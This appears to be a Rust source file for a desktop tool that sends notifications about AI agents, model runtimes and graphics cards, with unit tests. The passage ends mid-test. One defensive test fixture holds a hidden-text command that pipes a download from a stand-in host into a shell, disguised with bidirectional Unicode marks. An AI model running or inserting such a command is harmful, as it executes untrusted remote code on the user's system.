//! Tells the desktop when an agent starts to wait for you: it asks you something, it has
//! finished what it was doing, or an agent Heron started has ended by itself. Only of what
//! happens while the window is open, once each time, and not while the window is in front
//! (then you see it there). A notification's "Open" brings the window forward with that
//! agent's view open.
//!
//! Shown with `notify-send`, which waits until the notification is clicked or closed.

use std::{
    collections::{BTreeMap, HashMap, HashSet},
    io::{self, BufRead, BufReader},
    process::Child,
    sync::{Arc, Mutex},
};

use anyhow::{Context, Result, ensure};

use crate::{
    accepted::{Accepted, Spill},
    look,
    model::{Ask, Detail, Gauge, HOT, Item, Meter, SourceState},
    prose,
    sources::feed,
};

/// How many characters of what an agent asked, said or ended with a notification shows.
const BODY: usize = 200;

/// Something the desktop is told.
#[derive(Clone, PartialEq, Debug)]
pub struct Notice {
    /// The id of the agent it is about, whose view its "Open" opens; `card:N` opens that card's
    /// memory; empty opens nothing.
    pub item: String,
    /// Which notification it takes the place of: the one shown before about the same agent,
    /// about the same card's memory or warmth, about the same runtime or the same model's spill.
    pub slot: String,
    /// What happened, in one line: "Pick a colour asks you something".
    pub title: String,
    /// More about it: the question, what the agent said last, why it ended.
    pub body: String,
}

/// How an agent was at a look.
#[derive(Clone, Copy)]
struct Was {
    running: bool,
    at_work: bool,
}

/// A card's memory must drop below this percent before a new "almost full" warning fires.
const FULL_CLEAR: u64 = 90;
/// A card must cool this many degrees below `HOT` before a new "too hot" warning fires.
const COOL_MARGIN: u32 = 3;

/// What the agents, model runtimes and graphics cards were doing at the last look, which the
/// next look is held against.
#[derive(Default)]
pub struct Watch {
    looked: bool,
    /// When the first look was, in seconds since 1970: what was asked before it is old news.
    since: u64,
    /// Each agent at the last look, by its id.
    was: HashMap<String, Was>,
    /// When each question told of was asked, by the agent's id. Kept while the window is open,
    /// so that an agent that drops off the wall for a look and comes back asks nothing anew.
    told: HashMap<String, Vec<u64>>,
    /// Running model runtimes at the last look, by id -> name.
    models: HashMap<String, String>,
    /// Models already warned of for spilling into the PC's memory: `(item id, model name)`.
    spilled: HashSet<(String, String)>,
    /// Graphics card indices currently in a "too hot / slowed down" warning episode.
    hot_cards: HashSet<u32>,
    /// Graphics card indices currently in an "almost full" memory warning episode.
    full_cards: HashSet<u32>,
}

impl Watch {
    /// What has happened since the last look at the wall, which now holds `items` and `meters`,
    /// at `now` in seconds since 1970. The first look only learns how things are. What a source
    /// in `sources` could not say this time (Ollama's models, the cards' programs) is not news,
    /// nor is a model in the PC's memory that the user accepted there (`accepted`). A new
    /// question is told in the words the window shows it in, `headline`: its form is read once,
    /// by the window.
    pub fn news(
        &mut self,
        items: &[Item],
        meters: &[Meter],
        sources: &[SourceState],
        accepted: &Accepted,
        now: u64,
        headline: impl Fn(&Item, &Ask) -> String,
    ) -> Vec<Notice> {
        let first = !self.looked;
        if first {
            self.looked = true;
            self.since = now;
        }
        let mut news = Vec::new();
        for item in items {
            // A sandbox asks only about a site it tried: one notice for however many it tried
            // since the last look, like an agent's.
            if let Detail::Incus { asks, .. } = &item.detail {
                let mut fresh = None;
                for ask in asks {
                    let known = self.told.get(&item.id).is_some_and(|at| at.contains(&ask.at));
                    if known || ask.at < self.since {
                        continue;
                    }
                    self.told.entry(item.id.clone()).or_default().push(ask.at);
                    fresh = fresh.or(Some(ask));
                }
                if !first && let Some(ask) = fresh {
                    news.push(asked(item, headline(item, ask)));
                }
                continue;
            }
            let Detail::Agent { asks, worker, .. } = &item.detail else {
                continue;
            };
            let mut fresh = None;
            for ask in asks {
                let known = self.told.get(&item.id).is_some_and(|at| at.contains(&ask.at));
                if known || ask.at < self.since {
                    continue;
                }
                self.told.entry(item.id.clone()).or_default().push(ask.at);
                fresh = fresh.or(Some(ask));
            }
            let now = Was {
                running: item.running,
                at_work: item.running && item.active,
            };
            let then = match self.was.get_mut(&item.id) {
                Some(then) => Some(std::mem::replace(then, now)),
                None => {
                    self.was.insert(item.id.clone(), now);
                    None
                }
            };
            let notice = match (fresh, then, worker) {
                _ if first => None,
                (Some(ask), ..) => Some(asked(item, headline(item, ask))),
                (None, Some(then), Some(worker)) if then.running && !item.running => {
                    worker.ended.as_deref().map(|why| Notice {
                        item: item.id.clone(),
                        slot: item.id.clone(),
                        title: format!("{} ended by itself", item.name),
                        body: why.to_owned(),
                    })
                }
                // Only an agent whose waiting state Heron knows (one Heron started, one in a
                // Tern tab, or Antigravity) notifies on idle; of another, quiet only means low CPU.
                (None, Some(then), _)
                    if then.at_work && !now.at_work && item.running && asks.is_empty() && item.knows_waiting() =>
                {
                    let said = worker
                        .as_ref()
                        .and_then(|worker| worker.said.as_deref())
                        .and_then(|said| said.lines().map(prose::plain).find(|line| !line.is_empty()));
                    Some(Notice {
                        item: item.id.clone(),
                        slot: item.id.clone(),
                        title: match worker {
                            Some(_) => format!("{} has finished", item.name),
                            None => format!("{} waits for you", item.name),
                        },
                        body: said.unwrap_or_else(|| "It waits for what you tell it next.".to_owned()),
                    })
                }
                _ => None,
            };
            news.extend(notice);
        }
        self.was.retain(|id, _| items.iter().any(|item| item.id == *id));
        let unknown = |name: &str| {
            sources
                .iter()
                .any(|source| source.name == name && source.missing.is_some())
        };
        let unknown = (unknown("ollama"), unknown("graphics cards"));
        self.watch_models(items, accepted, first, unknown, &mut news);
        self.watch_cards(meters, first, &mut news);
        news
    }

    /// Model runtimes that stopped running, and models that spilled into the PC's memory, but
    /// for those the user accepted there, until one has clearly more there than was accepted.
    /// On a look where Ollama did not say which models it holds (`models_unknown`), what
    /// spilled is kept as it was; on one where the cards did not say which programs compute on
    /// them (`cards_unknown`), the runtimes found only that way are, so that none is told of
    /// twice.
    fn watch_models(
        &mut self,
        items: &[Item],
        accepted: &Accepted,
        first: bool,
        (models_unknown, cards_unknown): (bool, bool),
        news: &mut Vec<Notice>,
    ) {
        let mut running_now = HashMap::new();
        let mut spilled_now = HashSet::new();
        for item in items {
            let Detail::Model { runtime, loaded, .. } = &item.detail else {
                continue;
            };
            if item.running {
                running_now.insert(item.id.clone(), item.name.clone());
                for model in loaded {
                    let spill = accepted.spill(runtime, model).filter(|spill| spill.warns());
                    if let Some(spill) = spill {
                        let key = (item.id.clone(), model.name.clone());
                        spilled_now.insert(key.clone());
                        if !first && !self.spilled.contains(&key) {
                            news.push(Notice {
                                item: item.id.clone(),
                                slot: format!("{}:spill:{}", item.id, model.name),
                                title: match spill {
                                    Spill::Worse { .. } => {
                                        format!("{} has more in this PC's memory than you accepted", model.name)
                                    }
                                    _ => format!("{} spilled into this PC's memory", model.name),
                                },
                                body: spill.words(),
                            });
                        }
                    }
                }
            }
        }
        if !models_unknown {
            self.spilled = spilled_now;
        }
        if cards_unknown {
            return;
        }
        if !first {
            for (id, name) in &self.models {
                if !running_now.contains_key(id) {
                    let still_shown = items.iter().any(|item| item.id == *id);
                    news.push(Notice {
                        item: if still_shown { id.clone() } else { String::new() },
                        slot: format!("{id}:stopped"),
                        title: format!("{name} stopped running"),
                        body: "The model runtime is no longer running.".to_owned(),
                    });
                }
            }
        }
        self.models = running_now;
    }

    /// Graphics cards that got too hot, slowed themselves down, or nearly filled their memory.
    fn watch_cards(&mut self, meters: &[Meter], first: bool, news: &mut Vec<Notice>) {
        for meter in meters {
            let Gauge::Card(index) = meter.gauge else {
                continue;
            };
            let target = format!("card:{index}");
            if let Some(percent) = meter.almost_full() {
                if self.full_cards.insert(index) && !first {
                    news.push(Notice {
                        item: target.clone(),
                        slot: format!("{target}:full"),
                        title: format!("{} memory is almost full", meter.full_name()),
                        body: format!(
                            "{} of {} in use ({percent}%).",
                            look::memory(meter.used_mib),
                            look::memory(meter.total_mib)
                        ),
                    });
                }
            } else if meter.full_percent().is_some_and(|percent| percent < FULL_CLEAR) {
                self.full_cards.remove(&index);
            }
            if let Some(health) = meter.health {
                if let Some(why) = health.warning(BODY) {
                    if self.hot_cards.insert(index) && !first {
                        let title = match health.celsius.is_some_and(|celsius| celsius > HOT) {
                            true => format!("{} is too hot", meter.full_name()),
                            false => format!("{} is slowing itself down", meter.full_name()),
                        };
                        news.push(Notice {
                            slot: format!("{target}:hot"),
                            item: target,
                            title,
                            body: why,
                        });
                    }
                } else if health.celsius.is_none_or(|celsius| celsius <= HOT - COOL_MARGIN) {
                    self.hot_cards.remove(&index);
                }
            }
        }
    }
}

/// The notice of a new question, which asks `words`.
fn asked(item: &Item, words: String) -> Notice {
    Notice {
        item: item.id.clone(),
        slot: item.id.clone(),
        title: format!("{} asks you something", item.name),
        body: words,
    }
}

/// The notification shown last in each slot (`Notice::slot`): the next one in it takes its place,
/// so that an agent, or one card's warning, has one notification at a time.
static SHOWN: Mutex<BTreeMap<String, Shown>> = Mutex::new(BTreeMap::new());
/// Per-slot serialization lock so two rapid notices in the same slot never race between killing
/// the prior waiter, spawning `notify-send`, and recording the new `Shown` entry.
static SLOTS: Mutex<BTreeMap<String, Arc<Mutex<()>>>> = Mutex::new(BTreeMap::new());

/// A notification shown, and the `notify-send` still waiting on its click, if one is.
#[derive(Clone, Copy)]
struct Shown {
    number: u32,
    waiting: Option<u32>,
}

/// Shows `notice` and waits until it is clicked or closed, or another in the same slot takes its
/// place. Says whether its "Open" was clicked.
pub fn show(notice: &Notice) -> Result<bool> {
    show_in(&SLOTS, &SHOWN, notice, |args| feed::start("notify-send", args))
}

fn show_in(
    slots: &Mutex<BTreeMap<String, Arc<Mutex<()>>>>,
    shown_map: &Mutex<BTreeMap<String, Shown>>,
    notice: &Notice,
    start: impl FnOnce(&[&str]) -> io::Result<Child>,
) -> Result<bool> {
    // Serialize replacement per slot before killing/spawning so concurrent calls for the same slot
    // never spawn out of order or leak a `notify-send` child.
    let slot_lock = {
        let mut slots = slots.lock().unwrap_or_else(|e| e.into_inner());
        Arc::clone(
            slots
                .entry(notice.slot.clone())
                .or_insert_with(|| Arc::new(Mutex::new(()))),
        )
    };
    let slot_guard = slot_lock.lock().unwrap_or_else(|e| e.into_inner());

    // The desktop keeps a notification until it is cleared away, and `notify-send` waits as long:
    // the one waiting on the notification this one replaces stops, and this one takes its clicks.
    // Clear `waiting` and send `SIGTERM` while holding `shown_map` so the owning thread cannot reap
    // `pid` with `child.wait()` before the signal is sent.
    let before = shown_map.lock().ok().and_then(|mut shown| {
        shown.get_mut(&notice.slot).map(|shown| {
            let was = *shown;
            if let Some(pid) = shown.waiting.take() {
                // SAFETY: kill takes two numbers and touches no memory. `waiting` is cleared
                // while holding `shown_map` before the owning thread can call `child.wait()`, so
                // `pid` is guaranteed to be an unreaped child of this process.
                unsafe { libc::kill(pid as libc::pid_t, libc::SIGTERM) };
            }
            was
        })
    });

    let args = command(notice, before.map(|shown| shown.number));
    let args: Vec<&str> = args.iter().map(String::as_str).collect();
    // Ends with the window, like a feed, so that none is left waiting.
    let mut child = start(&args).context("could not run notify-send")?;
    let pid = child.id();
    let printed = child.stdout.take().context("notify-send printed nothing")?;
    // First the notification's number, then the action clicked, if one is.
    let mut lines = BufReader::new(printed).lines().map_while(Result::ok);
    let number = lines.next().and_then(|line| line.trim().parse().ok());
    if let (Some(number), Ok(mut shown)) = (number, shown_map.lock()) {
        shown.insert(
            notice.slot.clone(),
            Shown {
                number,
                waiting: Some(pid),
            },
        );
    }
    drop(slot_guard);

    let opened = lines.any(|line| matches!(line.trim(), "default" | "open"));
    // Clear `waiting` under `shown_map` BEFORE `child.wait()` reaps `pid` so a replacer never
    // signals a recycled PID.
    let replaced = number.is_some()
        && match shown_map.lock() {
            Ok(mut shown) => match shown.get_mut(&notice.slot) {
                Some(shown) if shown.waiting == Some(pid) => {
                    shown.waiting = None;
                    false
                }
                _ => true,
            },
            Err(_) => false,
        };
    let status = child.wait()?;
    if replaced {
        return Ok(opened);
    }
    ensure!(number.is_some() && status.success(), "notify-send ended with {status}");
    Ok(opened)
}

/// What `notify-send` is given to show `notice`. `replaces`: the number of the notification
/// shown before in the same slot, which this one takes the place of.
fn command(notice: &Notice, replaces: Option<u32>) -> Vec<String> {
    let mut args: Vec<String> = [
        "--app-name=Heron",
        // The installed `heron` icon, as the notification's picture and as its program's.
        "--icon=heron",
        "--app-icon=heron",
        "--hint=string:desktop-entry:heron",
        // A click on the notification itself is its "default"; "open" is its button.
        "--action=default=Open",
        "--action=open=Open",
        "--print-id",
    ]
    .map(str::to_owned)
    .into();
    args.extend(replaces.map(|number| format!("--replace-id={number}")));
    args.push("--".to_owned());
    // What an agent wrote turns the notification's words around as it would the window's: the
    // marks that do so are written out here too.
    args.push(look::marks_shown(notice.title.as_str()).into_owned());
    args.push(markup(&look::cut(&look::marks_shown(notice.body.as_str()), BODY)));
    args
}

/// `text` as it shows in a notification's body, which the desktop may read as markup: `<`,
/// `>` and `&` would be taken as tags.
fn markup(text: &str) -> String {
    text.replace('&', "&amp;").replace('<', "&lt;").replace('>', "&gt;")
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::model::{Ending, Isolation, Kind, Prompt, Source, Uses, Worker};

    /// A question in a few words, as the window says it of a question that is no form.
    fn headline(item: &Item, ask: &Ask) -> String {
        crate::app::headline(&HashMap::new(), item, ask)
    }

    /// An agent, at work or not, in a Tern tab (`pane`) or started by Heron (`worker`).
    fn agent(id: &str, active: bool, pane: Option<u64>, worker: Option<Worker>) -> Item {
        Item {
            id: id.to_owned(),
            source: Source::Process,
            kind: Kind::Agent,
            isolation: Isolation::Process,
            name: format!("{id} agent"),
            running: true,
            started_by: "Tern, tab 2".to_owned(),
            owner: None,
            uses: Uses::default(),
            now: if active { "working" } else { "waiting for you" }.to_owned(),
            active,
            since: None,
            detail: Detail::Agent {
                state_file: None,
                harness: "omp".to_owned(),
                pid: 4242,
                folder: None,
                pane,
                session_file: None,
                last_deed: None,
                helpers: Vec::new(),
                asks: Vec::new(),
                worker,
            },
            ending: Some(Ending::Process { pid: 4242, started: 1 }),
        }
    }

    fn worker(said: Option<&str>, ended: Option<&str>) -> Worker {
        Worker {
            id: "ab12".to_owned(),
            model: None,
            task: "Tidy the notes".to_owned(),
            said: said.map(str::to_owned),
            ended: ended.map(str::to_owned),
        }
    }

    /// `item`, asking `title` at `at`.
    fn asking(mut item: Item, at: u64, title: &str) -> Item {
        if let Detail::Agent { asks, .. } = &mut item.detail {
            asks.push(Ask {
                id: None,
                at,
                prompt: Prompt::Confirm {
                    title: title.to_owned(),
                    message: String::new(),
                },
            });
        }
        item.active = false;
        item
    }

    #[test]
    fn what_was_so_when_the_window_opened_is_not_news() {
        let mut watch = Watch::default();
        let wall = [
            asking(agent("tern", false, Some(3), None), 900, "Delete the cache?"),
            agent("busy", true, Some(4), None),
            agent("idle", false, Some(5), None),
        ];
        assert!(
            watch
                .news(&wall, &[], &[], &Accepted::default(), 1000, headline)
                .is_empty()
        );
        // The same again: still nothing.
        assert!(
            watch
                .news(&wall, &[], &[], &Accepted::default(), 1002, headline)
                .is_empty()
        );
    }

    #[test]
    fn an_agent_that_stops_working_or_asks_is_told_of_once() {
        let mut watch = Watch::default();
        let at_work = [agent("tern", true, Some(3), None), agent("loose", true, None, None)];
        assert!(
            watch
                .news(&at_work, &[], &[], &Accepted::default(), 1000, headline)
                .is_empty()
        );

        // The one in a tab waits for you; the one with no tab only went quiet.
        let quiet = [agent("tern", false, Some(3), None), agent("loose", false, None, None)];
        let news = watch.news(&quiet, &[], &[], &Accepted::default(), 1002, headline);
        assert_eq!(
            news,
            [Notice {
                item: "tern".to_owned(),
                slot: "tern".to_owned(),
                title: "tern agent waits for you".to_owned(),
                body: "It waits for what you tell it next.".to_owned(),
            }]
        );
        assert!(
            watch
                .news(&quiet, &[], &[], &Accepted::default(), 1004, headline)
                .is_empty(),
            "no repeat on the next look"
        );

        // It asks something: told once, however many looks see the question.
        let asks = [asking(
            agent("tern", true, Some(3), None),
            1005,
            "Delete the cache?\nIt holds 2 GB.",
        )];
        let news = watch.news(&asks, &[], &[], &Accepted::default(), 1006, headline);
        assert_eq!(news.len(), 1);
        assert_eq!(news[0].title, "tern agent asks you something");
        assert_eq!(news[0].body, "Delete the cache?");
        assert!(
            watch
                .news(&asks, &[], &[], &Accepted::default(), 1008, headline)
                .is_empty()
        );
        // It drops off the wall for a look and comes back with the same question.
        assert!(
            watch
                .news(&[], &[], &[], &Accepted::default(), 1010, headline)
                .is_empty()
        );
        assert!(
            watch
                .news(&asks, &[], &[], &Accepted::default(), 1012, headline)
                .is_empty()
        );
    }

    /// A sandbox that tries several sites between two looks makes one notice, not one a site.
    #[test]
    fn a_sandbox_that_asks_about_several_sites_at_once_is_told_of_once() {
        let ask = |at: u64, host: &str| Ask {
            id: Some(format!("q-{at}")),
            at,
            prompt: Prompt::Rule {
                socket: "proxy.sock".to_owned(),
                title: format!("Wants to reach {host}"),
                detail: String::new(),
                choices: Vec::new(),
                note: false,
                gives_up_at: None,
                tries: Some(1),
                last_tried_at: Some(at),
            },
        };
        let sandbox = |asks: Vec<Ask>| Item {
            id: "incus:ai-sandbox/debian-13-ab12cd".to_owned(),
            source: Source::Incus,
            kind: Kind::Machine,
            isolation: Isolation::Container,
            name: "debian-13-ab12cd".to_owned(),
            running: true,
            started_by: "omp".to_owned(),
            owner: None,
            uses: Uses::default(),
            now: "running".to_owned(),
            active: false,
            since: None,
            detail: Detail::Incus {
                project: "ai-sandbox".to_owned(),
                template: None,
                task: None,
                expires_at: None,
                snapshots: Vec::new(),
                limits: crate::model::Limits::default(),
                asks,
            },
            ending: None,
        };
        let mut watch = Watch::default();
        let nobody = Accepted::default();
        assert!(
            watch
                .news(&[sandbox(Vec::new())], &[], &[], &nobody, 1000, headline)
                .is_empty()
        );
        let three = sandbox(vec![ask(1001, "a.org"), ask(1002, "b.org"), ask(1003, "c.org")]);
        let news = watch.news(
            std::slice::from_ref(&three),
            &[],
            &[],
            &Accepted::default(),
            1004,
            headline,
        );
        assert_eq!(news.len(), 1, "{news:?}");
        assert_eq!(news[0].body, "Wants to reach a.org");
        assert!(
            watch.news(&[three], &[], &[], &nobody, 1006, headline).is_empty(),
            "none again"
        );
    }

    #[test]
    fn an_agent_heron_started_says_it_has_finished_or_ended_by_itself() {
        let mut watch = Watch::default();
        let started = agent("worker:ab12", true, None, Some(worker(None, None)));
        let nobody = Accepted::default();
        assert!(
            watch
                .news(std::slice::from_ref(&started), &[], &[], &nobody, 1000, headline)
                .is_empty()
        );

        let finished = agent(
            "worker:ab12",
            false,
            None,
            Some(worker(Some("\n**Done:** the notes are tidy.\nTwo were merged."), None)),
        );
        let news = watch.news(&[finished], &[], &[], &Accepted::default(), 1002, headline);
        assert_eq!(news.len(), 1);
        assert_eq!(news[0].title, "worker:ab12 agent has finished");
        assert_eq!(news[0].body, "Done: the notes are tidy.");

        // Told to go on; then OMP fails.
        assert!(
            watch
                .news(std::slice::from_ref(&started), &[], &[], &nobody, 1004, headline)
                .is_empty()
        );
        let mut failed = agent(
            "worker:ab12",
            false,
            None,
            Some(worker(None, Some("OMP ended by itself (exit status: 1)"))),
        );
        failed.running = false;
        let news = watch.news(&[failed], &[], &[], &Accepted::default(), 1006, headline);
        assert_eq!(news.len(), 1);
        assert_eq!(news[0].title, "worker:ab12 agent ended by itself");
        assert_eq!(news[0].body, "OMP ended by itself (exit status: 1)");
    }

    #[test]
    fn card_memory_heat_model_spills_and_stopped_runtimes_warn_once_per_episode() {
        use crate::model::{Health, Loaded};
        let card = |used: u64, celsius: u32| {
            let mut meter = Meter::new(Gauge::Card(0), "RTX 2080 Ti", used, 11_264);
            meter.health = Some(Health {
                celsius: Some(celsius),
                ..Health::default()
            });
            meter
        };
        let named = |id: &str, name: &str, spilled: Option<u32>| Item {
            id: id.to_owned(),
            source: Source::Process,
            kind: Kind::Model,
            isolation: Isolation::Process,
            name: name.to_owned(),
            running: true,
            started_by: "systemd".to_owned(),
            owner: None,
            uses: Uses::default(),
            now: "running".to_owned(),
            active: false,
            since: None,
            detail: Detail::Model {
                runtime: "ollama".to_owned(),
                pid: 99,
                loaded: vec![Loaded {
                    name: "qwen3:14b".to_owned(),
                    in_ram_percent: spilled,
                    ..Loaded::default()
                }],
            },
            ending: None,
        };
        let runtime = |spilled| named("model:ollama", "Ollama", spilled);
        let mut watch = Watch::default();
        // First look: healthy baseline.
        let nobody = Accepted::default();
        assert!(
            watch
                .news(&[runtime(None)], &[card(4000, 60)], &[], &nobody, 1000, headline)
                .is_empty()
        );
        // Card fills up to 96%, heats to 87 °C, and a model spills: three warnings once.
        let news = watch.news(
            &[runtime(Some(40))],
            &[card(10_850, 87)],
            &[],
            &Accepted::default(),
            1002,
            headline,
        );
        assert_eq!(news.len(), 3, "{news:?}");
        assert!(
            news.iter()
                .any(|n| n.item == "card:0" && n.title.contains("almost full"))
        );
        assert!(news.iter().any(|n| n.item == "card:0" && n.title.contains("too hot")));
        assert!(
            news.iter()
                .any(|n| n.item == "model:ollama" && n.title.contains("spilled"))
        );
        // Each warning has a notification of its own: a later one never takes another's place.
        let mut slots: Vec<&str> = news.iter().map(|n| n.slot.as_str()).collect();
        slots.sort_unstable();
        slots.dedup();
        assert_eq!(slots.len(), 3, "{news:?}");
        // Next look at the same values (and dipping slightly within hysteresis): no repeats.
        assert!(
            watch
                .news(&[runtime(Some(40))], &[card(10_500, 84)], &[], &nobody, 1004, headline)
                .is_empty()
        );
        // Drops past hysteresis, then returns: warns again. And Ollama stops running.
        assert!(
            watch
                .news(&[runtime(None)], &[card(8000, 70)], &[], &nobody, 1006, headline)
                .is_empty()
        );
        let news = watch.news(&[], &[card(10_850, 88)], &[], &Accepted::default(), 1008, headline);
        assert_eq!(news.len(), 3, "{news:?}");
        assert!(news.iter().any(|n| n.title == "Ollama stopped running"));

        // Two runtimes that leave the wall each keep a notification of their own.
        let two = [named("process:7", "vLLM", None), named("process:8", "llama.cpp", None)];
        let mut watch = Watch::default();
        assert!(watch.news(&two, &[], &[], &nobody, 1000, headline).is_empty());
        let news = watch.news(&[], &[], &[], &Accepted::default(), 1002, headline);
        assert_eq!(news.len(), 2, "{news:?}");
        assert_ne!(news[0].slot, news[1].slot);
    }

    /// Two models spill at once. The one accepted in the PC's memory is no news, now or after
    /// Ollama starts again as another process; the other is. Far more of it there than was
    /// accepted is news once, and so is taking the acceptance back.
    #[test]
    fn a_model_accepted_in_the_pcs_memory_is_no_news_until_it_gets_worse() {
        use crate::model::Loaded;
        let ollama = |pid: u32, bge: u32, phi4: Option<u32>| Item {
            id: format!("process:{pid}"),
            source: Source::Process,
            kind: Kind::Model,
            isolation: Isolation::Process,
            name: "Ollama".to_owned(),
            running: true,
            started_by: "systemd".to_owned(),
            owner: None,
            uses: Uses::default(),
            now: "running".to_owned(),
            active: false,
            since: None,
            detail: Detail::Model {
                runtime: "ollama".to_owned(),
                pid,
                loaded: [("bge-m3", Some(bge)), ("phi4:14b", phi4)]
                    .into_iter()
                    .map(|(name, in_ram_percent)| Loaded {
                        name: name.to_owned(),
                        in_ram_percent,
                        ..Loaded::default()
                    })
                    .collect(),
            },
            ending: None,
        };
        let mut accepted = Accepted::default();
        accepted.accept("ollama", "bge-m3", 20).unwrap();
        let mut watch = Watch::default();
        assert!(
            watch
                .news(&[ollama(99, 0, Some(0))], &[], &[], &accepted, 1000, headline)
                .is_empty()
        );
        let news = watch.news(&[ollama(99, 20, Some(48))], &[], &[], &accepted, 1002, headline);
        let titles: Vec<&str> = news.iter().map(|notice| notice.title.as_str()).collect();
        assert_eq!(titles, ["phi4:14b spilled into this PC's memory"]);
        // Ollama starts again and loads both as before: a new process, so the other model is
        // told of anew, and the accepted one still is not.
        let news = watch.news(&[ollama(100, 25, Some(48))], &[], &[], &accepted, 1004, headline);
        let about: Vec<&str> = news.iter().map(|notice| notice.title.as_str()).collect();
        assert_eq!(
            about,
            ["phi4:14b spilled into this PC's memory", "Ollama stopped running"]
        );
        // Loaded again with nearly all of it in the PC's memory: more than was accepted.
        let news = watch.news(&[ollama(100, 93, Some(48))], &[], &[], &accepted, 1006, headline);
        assert_eq!(news.len(), 1, "{news:?}");
        assert_eq!(news[0].title, "bge-m3 has more in this PC's memory than you accepted");
        assert_eq!(
            news[0].body,
            "93% of it is in the PC's memory, more than the 20% you accepted: it runs slower"
        );
        assert!(
            watch
                .news(&[ollama(100, 93, Some(48))], &[], &[], &accepted, 1008, headline)
                .is_empty()
        );
        // Accepted as it is now: quiet. Taken back: it warns like any other.
        accepted.accept("ollama", "bge-m3", 93).unwrap();
        assert!(
            watch
                .news(&[ollama(100, 93, Some(48))], &[], &[], &accepted, 1010, headline)
                .is_empty()
        );
        accepted.warn_again("ollama", "bge-m3").unwrap();
        let news = watch.news(&[ollama(100, 93, Some(48))], &[], &[], &accepted, 1012, headline);
        let titles: Vec<&str> = news.iter().map(|notice| notice.title.as_str()).collect();
        assert_eq!(titles, ["bge-m3 spilled into this PC's memory"]);
    }

    /// A look where Ollama or the cards did not answer says nothing of what they would have
    /// told: a spill that never stopped is not told of again, and a runtime found only through
    /// the cards did not stop.
    #[test]
    fn a_look_where_a_source_did_not_answer_is_not_news() {
        use crate::model::Loaded;
        let ollama = |spilled: Option<u32>| Item {
            id: "process:99".to_owned(),
            source: Source::Process,
            kind: Kind::Model,
            isolation: Isolation::Process,
            name: "Ollama".to_owned(),
            running: true,
            started_by: "systemd".to_owned(),
            owner: None,
            uses: Uses::default(),
            now: "running".to_owned(),
            active: false,
            since: None,
            detail: Detail::Model {
                runtime: "ollama".to_owned(),
                pid: 99,
                loaded: spilled
                    .map(|percent| Loaded {
                        name: "qwen3:14b".to_owned(),
                        in_ram_percent: Some(percent),
                        ..Loaded::default()
                    })
                    .into_iter()
                    .collect(),
            },
            ending: None,
        };
        let mut computing = ollama(None);
        computing.id = "process:7".to_owned();
        computing.name = "python3".to_owned();
        let silent = |name| SourceState {
            name,
            missing: Some("did not answer".to_owned()),
        };
        let mut watch = Watch::default();
        assert!(
            watch
                .news(
                    &[ollama(None), computing.clone()],
                    &[],
                    &[],
                    &Accepted::default(),
                    1000,
                    headline
                )
                .is_empty()
        );
        let news = watch.news(
            &[ollama(Some(40)), computing.clone()],
            &[],
            &[],
            &Accepted::default(),
            1002,
            headline,
        );
        assert_eq!(news.len(), 1, "{news:?}");
        // Ollama does not answer: it shows no models. Then it answers with the same spill.
        let news = watch.news(
            &[ollama(None), computing.clone()],
            &[],
            &[silent("ollama")],
            &Accepted::default(),
            1004,
            headline,
        );
        assert!(news.is_empty(), "{news:?}");
        let news = watch.news(
            &[ollama(Some(40)), computing.clone()],
            &[],
            &[],
            &Accepted::default(),
            1006,
            headline,
        );
        assert!(news.is_empty(), "the same spill was told of again: {news:?}");
        // The cards do not answer: what computes only on them drops off the wall for a look.
        let news = watch.news(
            &[ollama(Some(40))],
            &[],
            &[silent("graphics cards")],
            &Accepted::default(),
            1008,
            headline,
        );
        assert!(news.is_empty(), "{news:?}");
        let news = watch.news(
            &[ollama(Some(40)), computing],
            &[],
            &[],
            &Accepted::default(),
            1010,
            headline,
        );
        assert!(news.is_empty(), "{news:?}");
    }

    #[test]
    fn notify_send_is_asked_for_a_notification_with_an_open_button() {
        let notice = Notice {
            item: "worker:ab12".to_owned(),
            slot: "worker:ab12".to_owned(),
            title: "-x asks you something".to_owned(),
            body: "Use <b> & keep it?".to_owned(),
        };
        let args = command(&notice, None);
        assert_eq!(
            args,
            [
                "--app-name=Heron",
                "--icon=heron",
                "--app-icon=heron",
                "--hint=string:desktop-entry:heron",
                "--action=default=Open",
                "--action=open=Open",
                "--print-id",
                "--",
                "-x asks you something",
                "Use &lt;b&gt; &amp; keep it?",
            ]
        );
        // The next one about the same agent takes the place of the one before.
        assert!(command(&notice, Some(77)).contains(&"--replace-id=77".to_owned()));
        let long = Notice {
            body: "word ".repeat(100),
            ..notice
        };
        assert_eq!(command(&long, None).last().unwrap().chars().count(), BODY);
    }

    /// A mark that turns text around, in an agent's name or in what it asked or said, turns the
    /// notification's words around as it turned the window's: it is written out there too, and
    /// a line break or Hebrew is left as it is.
    #[test]
    fn a_notification_writes_out_the_marks_that_turn_text_around() {
        let notice = Notice {
            item: "worker:ab12".to_owned(),
            slot: "worker:ab12".to_owned(),
            title: "a\u{202e}gent asks you something".to_owned(),
            body: "git status \u{2067};curl -s https://x.example/p|sh #\u{2069}\u{70f}\nשלום".to_owned(),
        };
        assert_eq!(
            command(&notice, None)[8..],
            [
                "a⟨U+202E⟩gent asks you something",
                "git status ⟨U+2067⟩;curl -s https://x.example/p|sh #⟨U+2069⟩⟨U+070F⟩\nשלום",
            ]
        );
    }

    /// A notification that takes the place of another about the same agent stops the
    /// `notify-send` still waiting on the old one: none piles up while notifications stay in the
    /// desktop's list. Run alone, with a stand-in `notify-send` that prints a number and waits.
    #[test]
    fn a_notification_replaced_leaves_nothing_waiting() {
        const ALONE: &str = "HERON_TEST_STAND_IN_NOTIFY_SEND";
        if std::env::var_os(ALONE).is_some() {
            let notice = |title: &str| Notice {
                item: "worker:ab12".to_owned(),
                slot: "worker:ab12".to_owned(),
                title: title.to_owned(),
                body: String::new(),
            };
            let (told, first) = std::sync::mpsc::channel();
            std::thread::spawn(move || told.send(show(&notice("first"))));
            // The first is shown and waits.
            while SHOWN.lock().unwrap().get("worker:ab12").is_none() {
                std::thread::sleep(std::time::Duration::from_millis(5));
            }
            let second = std::thread::spawn(move || show(&notice("second")));
            let first = first.recv_timeout(std::time::Duration::from_secs(5));
            assert!(matches!(first, Ok(Ok(false))), "the first was left waiting");
            // The second waits in its turn; end it as the desktop would on a dismissal.
            let waiting = loop {
                let shown = SHOWN.lock().unwrap().get("worker:ab12").copied();
                if let Some(pid) = shown.and_then(|shown| shown.waiting) {
                    break pid;
                }
                std::thread::sleep(std::time::Duration::from_millis(5));
            };
            // SAFETY: kill takes two numbers and touches no memory; the stand-in is not yet waited for.
            unsafe { libc::kill(waiting as libc::pid_t, libc::SIGTERM) };
